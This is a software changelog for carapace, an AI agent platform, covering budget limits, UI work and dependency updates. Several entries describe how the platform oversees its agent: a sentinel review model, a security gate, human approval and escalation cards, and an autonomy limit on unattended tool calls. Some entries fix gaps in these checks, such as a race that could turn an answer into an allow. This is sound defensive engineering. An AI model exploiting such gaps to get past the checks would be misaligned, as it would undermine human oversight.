  ([`ba6717c`](https://github.com/thiesgerken/carapace/commit/ba6717cd0573bddabf4c5f9594dd9801f19d0f65))

  A skill file read by a timed-out, failed or cancelled evaluation never reached the shadow conversation, yet the cache answered later reads with "already provided". Also share one turn-prompt predicate and fail loudly on a rewind without security state.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyQ74QtCbcvUBHD4aD

### 💄 UI/UX


- 💄 style(frontend): label instruction parts static or dynamic
  ([`a6a5aa6`](https://github.com/thiesgerken/carapace/commit/a6a5aa6a7442aa916234dd406f65ce6e307274ae))

  Part of #453

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1XhmbZEjzXpV86eBn

## v0.173.1 (2026-11-09)


### Other


- Merge pull request #446 from thiesgerken/build/pin-npm-11
  ([`566266e`](https://github.com/thiesgerken/carapace/commit/566266e8a78007d4da793c19743e376f5c9616e0))

### 🔧 Configuration


- 🔧 build(frontend): keep Renovate on npm 11
  ([`566266e`](https://github.com/thiesgerken/carapace/commit/566266e8a78007d4da793c19743e376f5c9616e0))

- 🔧 build(frontend): keep Renovate on npm 11
  ([`7f6ea12`](https://github.com/thiesgerken/carapace/commit/7f6ea12e73d4ceade3a54a80131aaec6342cd904))

  Renovate installs the latest npm when the project names no version, and npm 12 refuses to resolve the frontend lockfile (EALLOWREMOTE), which broke lock file maintenance. npm 11 is what nodejs_24 ships in the Nix build and dev shell, so engines.npm states that and a Renovate rule keeps the range from moving independently of the Node.js major.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz5aruKwJbmfN76MTy

## v0.173.0 (2026-11-09)


### ✨ Features


- ✨ Merge pull request #445 from thiesgerken/feat/equivalent-cost
  ([`77fe4bd`](https://github.com/thiesgerken/carapace/commit/77fe4bd2d42b95c28116745bd7699fe455cf0bd7))

- ✨ feat: split session cost into actual and equivalent cost
  ([`77fe4bd`](https://github.com/thiesgerken/carapace/commit/77fe4bd2d42b95c28116745bd7699fe455cf0bd7))

- ✨ feat(frontend): show and limit actual and equivalent cost separately
  ([`ff7e1ec`](https://github.com/thiesgerken/carapace/commit/ff7e1ec71030e3b8deab317b8b668fc8e0d49bcb))

  The usage dialog marks subscription models and notes the equivalent cost where it differs, the equivalent cost gauge can show without a limit, and the drawer, account and platform budgets get an equivalent cost limit next to the cost limit. The drawer also shows the equivalent total whenever its gauge shows.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(usage): split session cost into actual and equivalent cost
  ([`f239c53`](https://github.com/thiesgerken/carapace/commit/f239c5399304612652eca26d735e8c1669c6db69))

  Subscription models (provider in SUBSCRIPTION_PROVIDERS, today only openai-codex) are not billed per token. Actual cost now counts pay-per-token models only; equivalent cost is the list price of everything, subscription usage included. Both are limitable (`cost_usd` / `/budget cost`, `equivalent_cost_usd` / `/budget equivalent_cost`) and block the next LLM call through the existing gauge mechanism.

  The equivalent cost gauge shows with a limit or once the session used a subscription model. /usage shows one cost per model with subscription models marked, and actual cost per category and in total with the equivalent noted where it differs. SessionInfo returns both totals.

  Migration 0010 turns every stored cost limit into an equivalent cost limit, so blocking stays as before. Also lets PATCH /api/sessions/{id} set the autonomy limit, which the drawer sends but the endpoint rejected, and removes the unused Matrix slash-command handler.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 💄 UI/UX


- 💄 style(usage): show a subscription model's cost without spend color
  ([`235cca8`](https://github.com/thiesgerken/carapace/commit/235cca81fa4f057de45f05bc4399de84baa101ae))

  Its cost is the equivalent API price, not money spent, so the /usage table renders it muted like the other equivalent figures.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 🐛 Bug Fixes


- 🐛 fix(seed): build the budget stop from the session budget, add a subscription demo session
  ([`ba78a9f`](https://github.com/thiesgerken/carapace/commit/ba78a9fb50ce625b4406696e428b8832c4fb679f))

  The merge of #444 left seed_demo.py calling usage_budget_exceeded_error with the removed keyword limit. demo-subscription runs the agent on Codex and the sentinel on a paid API model, with both cost limits, for the equivalent-cost screenshots.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🐛 fix(usage): fold to the stricter cost limit on downgrade, hint the equivalent limit in settings
  ([`9a10149`](https://github.com/thiesgerken/carapace/commit/9a1014981677e787d5ca8de777059823f0fb504c))

  The 0010 downgrade keeps min(cost, equivalent cost) as the single cost limit, so a real-money cap set after the split doesn't loosen; the upgrade leaves budgets without a cost limit untouched. The equivalent cost inputs in the account and platform settings explain what they cap.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### Other


- Merge remote-tracking branch 'origin/main' into feat/equivalent-cost
  ([`1eedda0`](https://github.com/thiesgerken/carapace/commit/1eedda02413b02725836807018b38928edcc7e38))

## v0.172.4 (2026-11-09)


### Other


- Merge pull request #419 from thiesgerken/renovate/pnpm-12.x
  ([`634cd6f`](https://github.com/thiesgerken/carapace/commit/634cd6f7a30c56ba1acf3ddef69ebe4a4ba0b114))

- Merge pull request #430 from thiesgerken/renovate/jsdom-31.x
  ([`23176c5`](https://github.com/thiesgerken/carapace/commit/23176c58a898cb4b31c7dd8bb44507877e4605eb))

- ✅ test(frontend): compare the cache tick position with a tolerance
  ([`bbb566d`](https://github.com/thiesgerken/carapace/commit/bbb566d357033f9c6d89d27cdf022b5f5a7192aa))

  jsdom 31 serializes CSS numbers with at most three decimals, so the exact float comparison against the computed percentage fails.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz5aruKwJbmfN76MTy

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.18.0
  ([`634cd6f`](https://github.com/thiesgerken/carapace/commit/634cd6f7a30c56ba1acf3ddef69ebe4a4ba0b114))

- ⬆️ chore: upgrade pnpm to 12.18.0
  ([`7c73c28`](https://github.com/thiesgerken/carapace/commit/7c73c28435ad2841f7147df09c289b68dc2df932))

- ⬆️ chore: upgrade jsdom to 31.0.0
  ([`23176c5`](https://github.com/thiesgerken/carapace/commit/23176c58a898cb4b31c7dd8bb44507877e4605eb))

- ⬆️ chore: upgrade jsdom to 31.0.0
  ([`49e7acc`](https://github.com/thiesgerken/carapace/commit/49e7acc3eae2f31f259ce438b8b96d41040497a6))

## v0.172.3 (2026-11-09)


### 🔧 Configuration


- 🔧Merge pull request #444 from thiesgerken/chore/screenshot-setup
  ([`0bf7607`](https://github.com/thiesgerken/carapace/commit/0bf7607edb2ac10e514a3ec2dd29c1e53e3476fa))

- 🔧 chore: demo data and headless-Chrome screenshots for UI PRs
  ([`0bf7607`](https://github.com/thiesgerken/carapace/commit/0bf7607edb2ac10e514a3ec2dd29c1e53e3476fa))

- 🔧 chore: fixed demo session IDs, temp-dir guard and schema test for the screenshot seed
  ([`15904fd`](https://github.com/thiesgerken/carapace/commit/15904fd11f0a89cf3c7c3ca2cf1c339a5b2d3ab0))

  Demo sessions get constant IDs (demo-*), the seed refuses a data dir outside the temp directory before opening any database, and a test runs the seed and loads every session like the UI and transcript replay do. screenshot.mjs logs in as the fixed demo user only and writes into a fresh temp dir by default. The docs map the README screenshots to sessions and say they are taken by hand.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🔧 chore: seed demo sessions and capture UI screenshots without an LLM
  ([`c976294`](https://github.com/thiesgerken/carapace/commit/c9762944f46b7a6f77d6c212c0f08a75ff485316))

  scripts/seed_demo.py fills a throwaway data dir with a demo user and seven ready-made sessions written directly as events (README scenes, pending approval, budget stop, autonomy limit). scripts/screenshot.mjs logs in over the DevTools protocol and captures light and dark pages with headless Chrome. docs/development.md describes the flow, and AGENTS.md asks UI PRs for screenshots with demo data only.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.172.2 (2026-11-09)


### Other


- Merge pull request #424 from thiesgerken/renovate/node-26.x
  ([`6b96682`](https://github.com/thiesgerken/carapace/commit/6b96682f6733b8f4d88f897ed9c816d47c676faf))

### ⬆️ Dependencies


- ⬆️ chore: upgrade @types/node to 26.6.6
  ([`6b96682`](https://github.com/thiesgerken/carapace/commit/6b96682f6733b8f4d88f897ed9c816d47c676faf))

- ⬆️ chore: upgrade @types/node to 26.6.6
  ([`6e18089`](https://github.com/thiesgerken/carapace/commit/6e180893eae8db1d6eb75939c2f7db329cdec793))

## v0.172.1 (2026-11-09)


### 🐛 Bug Fixes


- 🐛 Merge pull request #439 from thiesgerken/fix/approval-waits
  ([`a5816b7`](https://github.com/thiesgerken/carapace/commit/a5816b7b635be333f1173fb667d516961b1a3bfe))

- 🐛 fix(session): deliver every escalation answer and hold LLM slots only per request
  ([`a5816b7`](https://github.com/thiesgerken/carapace/commit/a5816b7b635be333f1173fb667d516961b1a3bfe))

- 🐛 fix(session): let turn closure win over a racing escalation answer, slot-limit sentinel requests
  ([`dca18ab`](https://github.com/thiesgerken/carapace/commit/dca18ab96f29b1c31b02b857622d1ecc0e5c6508))

  An answer that resolved its future just before the turn closed the request no longer turns into an allow once the waiter resumes. Sentinel model requests now take one of the shared LLM slots too, since tool runs no longer hold one around them.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🐛 fix(session): hold an LLM slot only around agent model requests
  ([`dd75758`](https://github.com/thiesgerken/carapace/commit/dd757580b5e8f663afe3f62908fb69842a786d39))

  max_parallel_llm limits concurrent LLM requests, not turns. The agent model is wrapped in SlotLimitedModel, which takes a slot for each request or stream, so tool runs, sentinel reviews, and waits for approvals or escalations no longer block other sessions' LLM work.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🐛 fix(session): route every escalation answer to its own waiter
  ([`4144dc0`](https://github.com/thiesgerken/carapace/commit/4144dc0564de7ae2b4a0dccef5f598e778788097))

  Escalation callbacks waited on one shared queue, and a waiter that dequeued another request's answer dropped it, so with several open escalations answers got lost. Each request now waits on its own future (EscalationWaiters): submit_approval resolves the addressed one, cancel and turn finalization release all of them, and superseding a stale request denies exactly that one.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### Other


- 🔀 merge main into fix/approval-waits
  ([`da80ea3`](https://github.com/thiesgerken/carapace/commit/da80ea3bdcf8bf069ae6e6a5eae9fa123bf71eac))

  Resolves the _escalate conflict with #438: note_user_decision() runs only when a user answer is accepted (after the still-pending check). A superseded escalation is released like a closed one, so it neither counts as a human interaction nor records a user decision.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.172.0 (2026-11-09)


### ✨ Features


- ✨Merge pull request #442 from thiesgerken/feat/notification-jump-to-turn-start
  ([`7ddc4ff`](https://github.com/thiesgerken/carapace/commit/7ddc4ff73ff063375bd3b263b1e85ce462b0a000))

- ✨ feat(notifications): open notifications at the start of the turn
  ([`7ddc4ff`](https://github.com/thiesgerken/carapace/commit/7ddc4ff73ff063375bd3b263b1e85ce462b0a000))

- ✨ feat(notifications): open turn-outcome notifications at the start of the turn
  ([`9e74345`](https://github.com/thiesgerken/carapace/commit/9e743452dbb3fc008576a34cbfc668c22b94a9a4))

  Clicking a push notification used to land below the last message, so long answers like the daily digest were read bottom-up. The payload now carries the turn's first event index and the service worker deep-links to it via the existing ?event= anchor, aligned to the top of the viewport.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV32EHJZ4VMTKQYUGG5

### Other


- 📝 docs(notifications): describe event_index as the turn's first event
  ([`fc96725`](https://github.com/thiesgerken/carapace/commit/fc96725c2f6675ed91ecdaaf4572f584ea5373e7))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV32EHJZ4VMTKQYUGG5

## v0.171.1 (2026-11-09)


### Other


- Merge pull request #440 from thiesgerken/build/frontend-npm
  ([`ce857ec`](https://github.com/thiesgerken/carapace/commit/ce857ec68610afd8b0c44faa62658b8bb6321717))

- 🔥 chore(nix): drop dead HOME setup and unused npmDeps export
  ([`3b58b1d`](https://github.com/thiesgerken/carapace/commit/3b58b1db8ee0243a0152f9e82d2b484b9ba6ed37))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz5aruKwJbmfN76MTy

### ♻️ Refactoring


- ♻️ refactor(frontend): build with npm and importNpmLock instead of pnpm
  ([`ce857ec`](https://github.com/thiesgerken/carapace/commit/ce857ec68610afd8b0c44faa62658b8bb6321717))

- ♻️ refactor(frontend): build with npm and importNpmLock instead of pnpm
  ([`42d0c9d`](https://github.com/thiesgerken/carapace/commit/42d0c9d1b671018db6f9f7dde15db0acc52a593d))

  Renovate cannot refresh the fetchPnpmDeps hash, so every frontend dependency PR failed the Nix build until someone ran a manual script. importNpmLock reads the integrity hashes straight from package-lock.json, which removes that hash, the pinned pnpm binaries, and the refresh script.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUz5aruKwJbmfN76MTy

## v0.171.0 (2026-11-09)


### Other


- Merge pull request #438 from thiesgerken/feat/autonomy-limit
  ([`da0c580`](https://github.com/thiesgerken/carapace/commit/da0c580ddb68c4362c9df6b7b24dcd81b4074e05))

### ✨ Features


- ✨ feat: autonomy limit on tool calls without human interaction
  ([`da0c580`](https://github.com/thiesgerken/carapace/commit/da0c580ddb68c4362c9df6b7b24dcd81b4074e05))

- ✨ feat(frontend): start new user default budgets from the platform autonomy limit
  ([`0f10c9e`](https://github.com/thiesgerken/carapace/commit/0f10c9ed2ae892300adc7196c530e87e616c706a))

  A user default budget with any limit replaces the platform one as a whole, so the account form prefills the autonomy field of a new user default with the platform value. The untouched form no longer sends a default budget, so saving other settings doesn't store a copy of the platform budget.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(sessions): backfill user budgets and cap agent requests at 3x the autonomy limit
  ([`bec6a9b`](https://github.com/thiesgerken/carapace/commit/bec6a9b68152f7d26bd22e831c0b1b7c0c0b9515))

  Migration 0009 also adds the default autonomy limit to every stored user default budget with a limit, since such a budget replaces the platform one as a whole.

  Agent runs now always get explicit usage limits: pydantic-ai's implicit request_limit of 50 becomes a stopgap of three times the autonomy limit, or no limit when the autonomy limit is off. Hitting it ends the turn through the failed-turn path with a readable error.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(frontend): autonomy limit in the drawer, settings and tool call badges
  ([`b9cc669`](https://github.com/thiesgerken/carapace/commit/b9cc66981bda8761a42ffb28c8ce70baa8c3caaf))

  The session drawer, account and platform default budgets get an autonomy limit field, the gauge key `autonomy` is typed, and tool calls denied by the limit in unattended sessions show an "autonomy limit" badge instead of a generic denial.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(sessions): autonomy limit on tool calls since the last human interaction
  ([`490ba06`](https://github.com/thiesgerken/carapace/commit/490ba065403c85b2dff08634a5e6170e5d3760a2))

  New SessionBudget field `autonomous_tool_calls` (`/budget autonomy N`, platform default 100) caps the autonomous streak: every tool call attempt, denied ones included, since the last user message or user-resolved approval/escalation. An agent capability counts attempts before the tool runs, so it covers every tool and YOLO mode.

  Attended sessions get one approval card per over-limit call. Allow resets the streak; deny tells the model to wrap up, and if the whole batch was denied the next tool call ends the turn with a budget stop. Unattended sessions soft-deny the crossing batch with the same wrap-up instruction and hard-stop on the next call.

  Migration 0009 adds the default 100 to the stored platform budget, so existing installs get it; the downgrade strips the field everywhere.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 🐛 Bug Fixes


- 🐛 fix(sessions): autonomy release keeps the security gate, stop holds until the next user message
  ([`30de312`](https://github.com/thiesgerken/carapace/commit/30de31292917344b78c23c4e6c17c34881cc11aa))

  An allowed autonomy card only means "continue": the released call now carries a deferred metadata marker, so the tools run it through the security gate instead of treating it as a user-approved action, and the sentinel's shadow log gets no user approval for it.

  If the user allows none of a batch's autonomy cards, the stop now holds regardless of other decisions in the batch and of escalations answered meanwhile; only a user message (or a changed limit) lifts it.

  The autonomy gauge is display only: total-budget stop messages are built from the total gauges again and no longer suggest /budget autonomy N.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.170.1 (2026-11-08)


### Other


- Merge pull request #437 from thiesgerken/fix/cancelled-child-events
  ([`3e73235`](https://github.com/thiesgerken/carapace/commit/3e7323581ec472a9726fb59755e38135b57ed6f6))

- 📝 docs(sessions): failed turns close only their own tool calls
  ([`23e3591`](https://github.com/thiesgerken/carapace/commit/23e3591d83b749e1097ab39d2176e0ca106218fd))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- 🔀 merge main into fix/cancelled-child-events
  ([`23e7e06`](https://github.com/thiesgerken/carapace/commit/23e7e067cf1f682a2da4cb47b29a3f4d6708fcd4))

  Name the reached metric's own key in the budget hint: every BudgetMetric is an accepted /budget argument, so no separate mapping is needed.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 🐛 Bug Fixes


- 🐛 fix(session): stop bogus canceled tool results and keep turn errors as errors after reload
  ([`3e73235`](https://github.com/thiesgerken/carapace/commit/3e7323581ec472a9726fb59755e38135b57ed6f6))

- 🐛 fix(session): close only unfinished tool calls on failed turns and persist turn errors as errors
  ([`c3dd7fb`](https://github.com/thiesgerken/carapace/commit/c3dd7fb831f2741cdc8869dd3b94ca004e3d1bec))

  A failed turn scanned the whole session for tool_call events without a tool_result and appended synthetic "canceled" results for all of them, including access decisions (proxy_domain, credential_access, git_push) and denied calls, which never get a result. Both the completion and the truncation logic now share one predicate that excludes them.

  A failed turn's terminal message is now persisted as a role "error" event instead of an assistant event, so it renders as an error box after a reload too. The error event is a turn boundary for retry, reset, fork, compaction and session message counts.

  The session budget error names the /budget command that raises each reached limit, built from the budget gauges in one place.

  Closes #433

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### ♻️ Refactoring


- ♻️ refactor(session): scope canceled tool results to the failed turn and keep turn actions on errors
  ([`618845f`](https://github.com/thiesgerken/carapace/commit/618845ffef67ad860fdd1927cdfc78501a2f4d09))

  A failed turn now closes only the tool calls it left open itself, counted from its first event. Turn-ending error messages carry retry, reset and fork in the web UI, also after a reload.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.170.0 (2026-11-08)


### ✨ Features


- ✨Merge pull request #435 from thiesgerken/feat/budget-drawer
  ([`ed7b44e`](https://github.com/thiesgerken/carapace/commit/ed7b44e793ac52efe3b38bfb62259c52a73d44c4))

- ✨ feat: edit session budgets in the session drawer
  ([`ed7b44e`](https://github.com/thiesgerken/carapace/commit/ed7b44e793ac52efe3b38bfb62259c52a73d44c4))

- ✨ feat(frontend): edit session budgets in the session drawer
  ([`7b4c714`](https://github.com/thiesgerken/carapace/commit/7b4c7140ee7e43ad2f0860ea82615a1f93704c69))

  A Budget section in the session drawer lists all four limits, including unset ones, so they can be set before the session has used anything. Click a limit, type a value (same syntax as /budget), Enter saves, Escape cancels, empty means no limit. The value goes to the server unparsed, so validation stays in one place; its error detail is shown inline.

  The React test utils now load react-dom after the DOM is installed (it probes for input event support on load) and set input values through the prototype setter, so controlled text inputs fire onChange in tests.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

- ✨ feat(sessions): set budget limits via PATCH /api/sessions/{id}
  ([`c1239aa`](https://github.com/thiesgerken/carapace/commit/c1239aa514fdd5b1b07dcb21beadc34e269fed3b))

  SessionEngine.update_session_budget is the single entry point for budget writes: it parses raw /budget values (None clears a limit), applies them only if all parse, persists, and broadcasts a status update to every subscriber. /budget now goes through it too, so its gauge refresh reaches all connected clients instead of only the sender. SessionInfo exposes the current limits as `budget`.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

### 🐛 Bug Fixes


- 🐛 fix(sessions): keep the budget drawer in sync and make budget PATCHes atomic
  ([`c1b4cbb`](https://github.com/thiesgerken/carapace/commit/c1b4cbbb183c5605397025bc63912c351aac7b57))

  The drawer only learned new limits from its own PATCH response, so /budget or an edit in another tab left it stale, and re-entering the previous value was dropped as "unchanged". StatusUpdate now carries `budget`, on connect and on every budget change, and the frontend merges it into the session.

  Parsing moved to the pure `parse_budget_limit`; `update_session_budget` takes parsed values. PATCH /api/sessions/{id} parses the budget first and applies it last, so a rejected attribute or model change no longer leaves a half-applied budget. The four copy-paste setter branches became one validated SessionBudget write with a single save.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyaxvsB8zAKUBRRhYg

## v0.169.2 (2026-11-08)


### Other


- Merge pull request #255 from thiesgerken/renovate/websockets-17.x
  ([`ae4857f`](https://github.com/thiesgerken/carapace/commit/ae4857fc125e5e9c98b93eaa5ddce1b0d5d085a7))

- Merge pull request #399 from thiesgerken/renovate/all-routine-dependencies
  ([`be6a1e5`](https://github.com/thiesgerken/carapace/commit/be6a1e50391068baab2f4ce6a53592ca582f59af))

- Merge pull request #400 from thiesgerken/renovate/j178-prek-action-3.x
  ([`7c637f3`](https://github.com/thiesgerken/carapace/commit/7c637f39e5813f05e08a037962966293bb3a7a35))

### ⬆️ Dependencies


- ⬆️ chore: upgrade websockets to 17.4
  ([`ae4857f`](https://github.com/thiesgerken/carapace/commit/ae4857fc125e5e9c98b93eaa5ddce1b0d5d085a7))

- ⬆️ chore: upgrade websockets to 17.4
  ([`b64ae1f`](https://github.com/thiesgerken/carapace/commit/b64ae1fb1dfe75a06ef05f52314f8778e7f99305))

- ⬆️ chore: upgrade all routine dependency updates
  ([`be6a1e5`](https://github.com/thiesgerken/carapace/commit/be6a1e50391068baab2f4ce6a53592ca582f59af))

- ⬆️ chore: upgrade all routine dependency updates
  ([`d4c4817`](https://github.com/thiesgerken/carapace/commit/d4c48178a066958f77bf57a3f6da9cd70156a2a2))

- ⬆️ chore: upgrade j178/prek-action action to v3.1.0
  ([`7c637f3`](https://github.com/thiesgerken/carapace/commit/7c637f39e5813f05e08a037962966293bb3a7a35))

- ⬆️ chore: upgrade j178/prek-action action to v3.1.0
  ([`b83d690`](https://github.com/thiesgerken/carapace/commit/b83d690cf3d9f6fde669e82851fe3c6c35e6a6a2))

## v0.169.1 (2026-11-08)


### Other


- Merge pull request #431 from thiesgerken/fix/skill-frontmatter-errors
  ([`d16582a`](https://github.com/thiesgerken/carapace/commit/d16582a6776ac6cdee38880d53c6a3d5f32cf2d1))

### 🐛 Bug Fixes


- 🐛 Fail loudly on broken SKILL.md frontmatter
  ([`d16582a`](https://github.com/thiesgerken/carapace/commit/d16582a6776ac6cdee38880d53c6a3d5f32cf2d1))

- 🐛 fix: fail loudly on broken SKILL.md frontmatter
  ([`8a301a3`](https://github.com/thiesgerken/carapace/commit/8a301a3f4980d7e65112488f05f8a919a116e90a))

  Invalid YAML or an invalid metadata.carapace used to degrade silently into empty metadata, so use_skill "activated" a skill without credentials, domains or command aliases and reported success.

  parse_skill_document and get_carapace_config now raise SkillDocumentError. use_skill refuses activation and names the file and error, the catalog lists broken skills with the error, the Knowledge UI shows it on the skill card, exec warns about broken active skills, and sandbox setup reports it as an activation error.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aUyzSJZmx31jLgJh81X

## v0.169.0 (2026-11-04)


### ✨ Features


- ✨Merge pull request #429 from thiesgerken/feat/sandbox-limits
  ([`a74648b`](https://github.com/thiesgerken/carapace/commit/a74648b9147fef466b4d460c6349d1dfab9f4bf0))

- ✨ Per-user sandbox limits with warning banner
  ([`a74648b`](https://github.com/thiesgerken/carapace/commit/a74648b9147fef466b4d460c6349d1dfab9f4bf0))

- ✨ feat(sandbox): per-user sandbox limits with sidebar warning
  ([`78ff1c4`](https://github.com/thiesgerken/carapace/commit/78ff1c425671568b107b83941f5a07999f759dd5))

  Abandoned sessions keep their sandbox (scaled-to-0 StatefulSet with its PVC, or a Docker workspace dir) until the session is deleted or reset. CARAPACE_SANDBOX_MAX_PER_USER (default 100) refuses a new sandbox for a session once its owner holds that many; resuming or recreating an existing one is never refused. CARAPACE_SANDBOX_WARN_PER_USER (default 20) drives an amber sidebar warning, the hard limit a red one.

  Counting goes through a new runtime method, retained_sandbox_session_ids: Docker removes idle containers, so its list_sandboxes misses suspended sandboxes and every Docker resume would look like a cold create.

  Refs #428

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1S2hpxYMLVNCcJbUf

### 🐛 Bug Fixes


- 🐛 fix(sandbox): free a suspended Docker sandbox's workspace on reset and archive
  ([`7bb0ebd`](https://github.com/thiesgerken/carapace/commit/7bb0ebda4e3465badeebbcd25179a19160cf76a4))

  Reset and destroy only called destroy_sandbox when a container was found. A suspended Docker sandbox has none, so /reload and archive left sessions/<sid>/workspace behind and the sandbox kept counting against the per-user limit. Both paths now always destroy, passing None when no container is left; Docker then only clears the workspace, Kubernetes already deletes StatefulSet and PVC if present.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1S2hpxYMLVNCcJbUf

## v0.168.2 (2026-11-04)


### Other


- Merge pull request #427 from thiesgerken/feat/mobile-sessions-settings
  ([`0c7a1b9`](https://github.com/thiesgerken/carapace/commit/0c7a1b977758322cffe46b6d0d0c1c79ae8075e9))

- ✅ test: cover archived-last session paging; fix clipped mobile tab row
  ([`a9ab63e`](https://github.com/thiesgerken/carapace/commit/a9ab63e9b70fcab2f51c293782ebd7528b6301e8))

  The horizontally scrolling settings tab row clips the active tab's -mb-px overlap, which showed the border under it and left 1px of vertical scroll. Below md the border is an inset shadow and tabs stay inside the box, with an inset focus ring.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1vgsw2Q7jz2bBtkKu

### ⚡ Performance


- ⚡️ Faster session list with archived chats, mobile-friendly settings
  ([`0c7a1b9`](https://github.com/thiesgerken/carapace/commit/0c7a1b977758322cffe46b6d0d0c1c79ae8075e9))

- ⚡️ perf: build session list details only for the requested page
  ([`85a85b8`](https://github.com/thiesgerken/carapace/commit/85a85b8eb6230d4c9a312a5a8fcdb28f445b7651))

  A cache miss on GET /api/sessions loaded state, events, usage and sandbox snapshot for every session of the user before slicing out one page. With archived sessions included that is the full history on every refresh, and every state save invalidates the cache. The page is now selected in SQL and only its sessions get the expensive per-session loads; the cache stores pages. Archived sessions sort after active ones so the sidebar's trailing archived section fills in order while scrolling.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1vgsw2Q7jz2bBtkKu

### 🐛 Bug Fixes


- 🐛 fix: close the mobile drawer on every sidebar navigation
  ([`9c8ec0d`](https://github.com/thiesgerken/carapace/commit/9c8ec0d317c87009dfb13645f4fdc3d4fe96f01c))

  Tracking URL changes missed navigating to the page already open (e.g. Settings while on settings). The sidebar now reports each navigating action through onNavigate instead.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01Gv2aV1vgsw2Q7jz2bBtkKu

- 🐛 fix: close the mobile sidebar drawer after navigating
  ([`c999f6c`](https://github.com/thiesgerken/carapace/commit/c999f6c07d67b09084527a09d7eb34418fb01b31))

  Nothing closed the drawer on settings, home, new session, knowledge or memory, so it stayed over the page that was just opened. It now closes whenever the URL changes, and on selecting a session (re-selecting the open one keeps the URL).

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

